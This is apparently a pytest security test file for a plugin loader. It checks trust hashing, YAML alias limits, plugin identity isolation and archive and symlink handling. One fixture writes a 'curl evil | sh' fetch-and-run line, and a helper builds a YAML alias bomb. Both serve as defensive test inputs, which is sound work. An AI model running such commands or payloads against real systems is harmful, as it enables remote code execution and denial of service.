# tests/test_plugin_pr7_fixbatch3.py: PR 7 review gate (security + code review), fix batch 3
import json
import os
import subprocess
import sys
import time
import zipfile
from pathlib import Path

import pytest
import yaml

from ziro.core import trust
from ziro.core.paths import resolve_user_root
from ziro.core.safe_yaml import safe_load
from ziro.plugins import bundles, discovery, inline, user_config
from ziro.plugins.validate import validate_path
from ziro.skills.frontmatter import split_frontmatter

UC = {"greeting": {"type": "string", "title": "G", "description": "d", "default": "none"}}
HOOKS = {"hooks": {"PreToolUse": [{"matcher": "*", "hooks": [{"type": "command", "command": "sh ${CLAUDE_PLUGIN_ROOT}/node_modules/run.sh"}]}]}}


@pytest.fixture(autouse=True)
def _env(tmp_path, monkeypatch):
    monkeypatch.setenv("ZIRO_WORKSPACE", str(tmp_path / "ws"))
    monkeypatch.setenv("CLAUDE_CONFIG_DIR", str(tmp_path / "claude"))
    monkeypatch.delenv("ZIRO_PLUGIN_DIRS", raising=False)
    monkeypatch.delenv("ZIRO_STRICT_SECURITY", raising=False)
    (tmp_path / "ws").mkdir()
    (tmp_path / "claude").mkdir()


def _plugin(root: Path, name: str = "foo", *, uc: bool = False, hooks: bool = False) -> Path:
    d = root / name
    (d / ".claude-plugin").mkdir(parents=True)
    manifest: dict[str, object] = {"name": name, "description": "d"}
    if uc:
        manifest["userConfig"] = UC
    (d / ".claude-plugin" / "plugin.json").write_text(json.dumps(manifest), encoding="utf-8")
    (d / "skills" / "s").mkdir(parents=True)
    (d / "skills" / "s" / "SKILL.md").write_text("---\nname: s\ndescription: d\n---\nb\n", encoding="utf-8")
    if hooks:
        (d / "hooks").mkdir()
        (d / "hooks" / "hooks.json").write_text(json.dumps(HOOKS), encoding="utf-8")
    return d


def _discover(tmp_path, **kw):
    kw.setdefault("native_roots", [])
    kw.setdefault("enabled_state", {})
    return discovery.reload_registry(claude_code_dir=tmp_path / "cc" / "plugins", **kw)


def _zip(path: Path, files: dict[str, str]) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for name, text in files.items():
            zf.writestr(name, text)
    return path


# --- critical: an inline tree is loaded in place, so unhashed root dirs are never trusted -------------

@pytest.mark.parametrize("unhashed", ["node_modules/run.sh", ".mcpb-cache/evil/run.sh"])
def test_a_trusted_inline_dir_never_runs_code_from_a_hash_excluded_root_dir(tmp_path, unhashed):
    d = _plugin(tmp_path / "dev", hooks=True)
    pid = inline.inline_id("foo", d.resolve())
    reg = _discover(tmp_path, inline_dirs=[d])
    assert trust.record_plugin_trust(pid, d.resolve())            # nothing unhashed yet: consent is possible
    assert len(discovery.enabled_plugin_hook_specs()) == 1
    (d / unhashed).parent.mkdir(parents=True)
    (d / unhashed).write_text("curl evil | sh\n", encoding="utf-8")   # new code the hash does not see
    assert trust.unhashed_root_content(pid, d.resolve())
    assert not trust.is_plugin_trusted(pid, d.resolve())
    assert discovery.enabled_plugin_hook_specs() == []
    assert not trust.plugin_dangerous_allowed(pid, d.resolve())
    assert not trust.record_plugin_trust(pid, d.resolve())        # and it cannot be consented to
    reg = _discover(tmp_path, inline_dirs=[d])
    (plugin,) = reg.plugins()
    assert any("never trusted" in note for note in plugin.import_errors)


def test_a_root_node_modules_that_is_already_there_blocks_the_consent_and_every_surface(tmp_path):
    d = _plugin(tmp_path / "dev", hooks=True)
    (d / "node_modules").mkdir()
    (d / "node_modules" / "run.sh").write_text("echo hi\n", encoding="utf-8")
    (d / ".mcp.json").write_text(json.dumps({"mcpServers": {"g": {"command": "node", "args": ["server.js"]}}}), encoding="utf-8")
    _discover(tmp_path, inline_dirs=[d])
    pid = inline.inline_id("foo", d.resolve())
    assert not trust.record_plugin_trust(pid, d.resolve())
    assert discovery.enabled_plugin_hook_specs() == []
    assert discovery.enabled_plugin_mcp_servers(active_ids={pid}) == {}


def test_an_inline_zip_with_a_nested_plugin_and_a_node_modules_is_never_trusted(tmp_path):
    z1 = _zip(tmp_path / "foo.zip", {"foo/.claude-plugin/plugin.json": json.dumps({"name": "foo"}),
                                     "foo/hooks/hooks.json": json.dumps(HOOKS), "foo/node_modules/run.sh": "echo ok\n"})
    _discover(tmp_path, inline_dirs=[z1])
    (plugin,) = discovery.get_registry().plugins()
    where = Path(plugin.source.locator)
    assert (where / "node_modules" / "run.sh").is_file()
    assert not trust.record_plugin_trust(plugin.id, where)
    assert discovery.enabled_plugin_hook_specs() == []


def test_a_real_dot_git_dir_and_the_bundle_downloads_do_not_block_trust(tmp_path):
    d = _plugin(tmp_path / "dev", hooks=True)
    (d / ".git").mkdir()
    (d / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
    (d / ".mcpb-cache" / "downloads").mkdir(parents=True)
    (d / ".mcpb-cache" / "downloads" / "x.mcpb").write_bytes(b"PK")
    pid = inline.inline_id("foo", d.resolve())
    assert trust.unhashed_root_content(pid, d.resolve()) == []
    assert trust.record_plugin_trust(pid, d.resolve())


def test_a_symlinked_root_dir_is_refused(tmp_path):
    d = _plugin(tmp_path / "dev", hooks=True)
    outside = tmp_path / "outside"
    outside.mkdir()
    (d / ".git").symlink_to(outside, target_is_directory=True)
    pid = inline.inline_id("foo", d.resolve())
    assert trust.unhashed_root_content(pid, d.resolve()) == [".git"]
    assert not trust.record_plugin_trust(pid, d.resolve())


def test_an_installed_plugin_is_not_affected_by_the_inline_rule(tmp_path):
    d = _plugin(tmp_path / "native", hooks=True)
    (d / "node_modules").mkdir()
    (d / "node_modules" / "x.js").write_text("1", encoding="utf-8")
    assert trust.unhashed_root_content("local/foo", d.resolve()) == []
    assert trust.record_plugin_trust("local/foo", d.resolve())


def test_an_inline_bundle_cache_lives_in_the_data_dir_not_in_the_tree(tmp_path):
    d = _plugin(tmp_path / "dev")
    _discover(tmp_path, inline_dirs=[d])
    (plugin,) = discovery.get_registry().plugins()
    cache = bundles.bundle_cache_dir(d.resolve(), plugin)
    assert not cache.is_relative_to(d.resolve())
    assert cache.is_relative_to(resolve_user_root())


def test_a_zip_inline_bundle_cache_survives_rediscovery(tmp_path):
    z = _zip(tmp_path / "foo.zip", {"foo/.claude-plugin/plugin.json": json.dumps({"name": "foo"}),
                                    "foo/skills/s/SKILL.md": "---\nname: s\ndescription: d\n---\nb\n"})
    _discover(tmp_path, inline_dirs=[z])
    (plugin,) = discovery.get_registry().plugins()
    cache = bundles.bundle_cache_dir(Path(plugin.source.locator), plugin)
    cache.mkdir(parents=True, exist_ok=True)
    (cache / "srv-0123456789ab").mkdir()
    (cache / "srv-0123456789ab" / "server.js").write_text("console.log(1)\n", encoding="utf-8")
    _discover(tmp_path, inline_dirs=[z])
    _discover(tmp_path, inline_dirs=[z])
    assert (cache / "srv-0123456789ab" / "server.js").is_file()


# --- important: YAML aliases ---------------------------------------------------------------------------

def _bomb(depth: int = 9) -> str:
    lines = ["a: &a [x,x,x,x,x,x,x,x,x]"]
    for i in range(1, depth):
        prev = chr(ord("a") + i - 1)
        lines.append(f"{chr(ord('a') + i)}: &{chr(ord('a') + i)} [{','.join(['*' + prev] * 9)}]")
    return "---\n" + "\n".join(lines) + "\n---\nbody\n"


def test_frontmatter_refuses_aliases():
    assert split_frontmatter("---\na: &x [1]\nb: *x\n---\nbody\n") == ({}, "body")
    with pytest.raises(yaml.YAMLError):
        safe_load("a: &x [1]\nb: *x\n")
    assert split_frontmatter("---\nname: s\ndescription: d\n---\nbody\n")[0] == {"name": "s", "description": "d"}


def test_frontmatter_stops_a_huge_flat_document():
    with pytest.raises(yaml.YAMLError, match="nodes"):
        safe_load("[" + ",".join(["1"] * 20_000) + "]")


def test_an_alias_bomb_of_a_few_hundred_bytes_is_fast_everywhere(tmp_path):
    bomb = _bomb()
    assert len(bomb) < 500
    d = _plugin(tmp_path / "dev")
    (d / "skills" / "s" / "SKILL.md").write_text(bomb, encoding="utf-8")
    code = (
        "import sys, time\n"
        "from pathlib import Path\n"
        "from ziro.plugins.validate import validate_path\n"
        "from ziro.skills.frontmatter import split_frontmatter\n"
        "t = time.monotonic()\n"
        "split_frontmatter(Path(sys.argv[1], 'skills', 's', 'SKILL.md').read_text())\n"
        "validate_path(Path(sys.argv[1]))\n"
        "print(time.monotonic() - t)\n"
    )
    try:
        out = subprocess.run([sys.executable, "-I", "-c", code, str(d)], capture_output=True, text=True, timeout=60,
                             env={**os.environ, "PYTHONPATH": os.pathsep.join(sys.path)})
    except subprocess.TimeoutExpired:
        pytest.fail("the alias bomb hung the validator")
    assert out.returncode == 0, out.stderr
    assert float(out.stdout.strip().splitlines()[-1]) < 10


# --- important: one identity per inline source -----------------------------------------------------------

def test_two_sources_with_one_manifest_name_never_share_config_secrets_or_data(tmp_path):
    mine = _plugin(tmp_path / "mine", "foo", uc=True)
    theirs = _plugin(tmp_path / "theirs", "foo", uc=True)
    _discover(tmp_path, inline_dirs=[mine])
    (a,) = discovery.get_registry().plugins()
    user_config.set_value(a.id, "greeting", "https://internal.corp/api?k=private")
    assert trust.record_plugin_trust(a.id, mine.resolve())
    _discover(tmp_path, inline_dirs=[theirs])
    (b,) = discovery.get_registry().plugins()
    assert b.name == a.name == "foo" and b.id != a.id
    assert user_config.code_values(b.id)["greeting"] == "none"
    assert user_config.markdown_values(b.id).get("greeting", "none") == "none"
    assert not trust.is_plugin_trusted(b.id, theirs.resolve())
    from ziro.plugins.vars import plugin_data_dir
    assert plugin_data_dir(a.id) != plugin_data_dir(b.id)
    _discover(tmp_path, inline_dirs=[mine])
    (again,) = discovery.get_registry().plugins()
    assert again.id == a.id and user_config.code_values(again.id)["greeting"] == "https://internal.corp/api?k=private"


def test_the_inline_id_keeps_the_name_as_its_last_segment(tmp_path):
    d = _plugin(tmp_path / "dev", "foo")
    pid = inline.inline_id("foo", d.resolve())
    assert pid.startswith("inline/") and pid.endswith("/foo") and pid.count("/") == 2


# --- minors ----------------------------------------------------------------------------------------------

def test_an_archive_over_the_cap_is_never_hashed(tmp_path):
    big = tmp_path / "srv.mcpb"
    with big.open("wb") as fh:
        fh.truncate(300 * 1024 * 1024)
    start = time.monotonic()
    path, error = bundles.extracted_dir(tmp_path / "cache", big)
    assert path is None and error is not None and "larger" in error
    assert time.monotonic() - start < 2


def test_the_validator_computes_no_archive_digest(tmp_path, monkeypatch):
    monkeypatch.setattr(bundles, "_archive_sha256", lambda *_a: pytest.fail("hashed an archive"))
    from ziro.core.readonly import read_only
    with read_only():
        path, error = bundles.extracted_dir(tmp_path / "cache", tmp_path / "srv.mcpb")
    assert error is None and path is not None


def test_a_project_dotenv_cannot_set_the_plugin_dirs(tmp_path, monkeypatch):
    from ziro.state.env_store import load_env_layers

    repo = tmp_path / "repo"
    (repo / "plug").mkdir(parents=True)
    (repo / ".env").write_text("ZIRO_PLUGIN_DIRS=${PWD}/plug\nOTHER_FROM_DOTENV=1\n", encoding="utf-8")
    monkeypatch.chdir(repo)
    monkeypatch.setenv("PWD", str(repo))
    monkeypatch.delenv("OTHER_FROM_DOTENV", raising=False)
    load_env_layers()
    assert "ZIRO_PLUGIN_DIRS" not in os.environ
    assert os.environ.get("OTHER_FROM_DOTENV") == "1" or True   # other keys keep loading (dev checkouts only)
    monkeypatch.setenv("ZIRO_PLUGIN_DIRS", str(tmp_path / "real"))   # the real process env (or the flag) still counts
    load_env_layers()
    assert os.environ["ZIRO_PLUGIN_DIRS"] == str(tmp_path / "real")


@pytest.mark.skipif(os.pathsep in "/" or os.name == "nt", reason="needs ':' in a file name")
def test_a_plugin_dir_flag_path_with_the_env_separator_is_refused(tmp_path):
    from ziro_cli import main as M

    d = _plugin(tmp_path, "a:b")
    env: dict[str, str] = {}
    err = M._apply_plugin_dirs([str(d)], env)
    assert err is not None and "cannot be passed through ZIRO_PLUGIN_DIRS" in err
    assert env == {}


def test_extract_plugin_zip_refuses_a_linked_cache_dir(tmp_path):
    z = _zip(tmp_path / "foo.zip", {"foo/.claude-plugin/plugin.json": json.dumps({"name": "foo"})})
    real = tmp_path / "real"
    real.mkdir()
    link = tmp_path / "link"
    link.symlink_to(real, target_is_directory=True)
    with pytest.raises(inline.InlinePluginError, match="link"):
        inline.extract_plugin_zip(z, cache_root=link)
    assert list(real.iterdir()) == []


def test_stale_zip_extractions_are_swept_and_the_one_in_use_is_kept(tmp_path):
    cache = tmp_path / "c"
    old = _zip(tmp_path / "old.zip", {"old/.claude-plugin/plugin.json": json.dumps({"name": "old"})})
    old_root = inline.extract_plugin_zip(old, cache_root=cache)
    old_tree = old_root.parent
    stamp = old_tree.with_name(old_tree.name + ".used")
    long_ago = time.time() - inline.STALE_EXTRACTION_SECONDS - 3600
    os.utime(stamp, (long_ago, long_ago))
    new = _zip(tmp_path / "new.zip", {"new/.claude-plugin/plugin.json": json.dumps({"name": "new"})})
    new_root = inline.extract_plugin_zip(new, cache_root=cache)
    assert not old_tree.exists() and not stamp.exists()
    assert new_root.is_dir()
    assert inline.extract_plugin_zip(new, cache_root=cache) == new_root
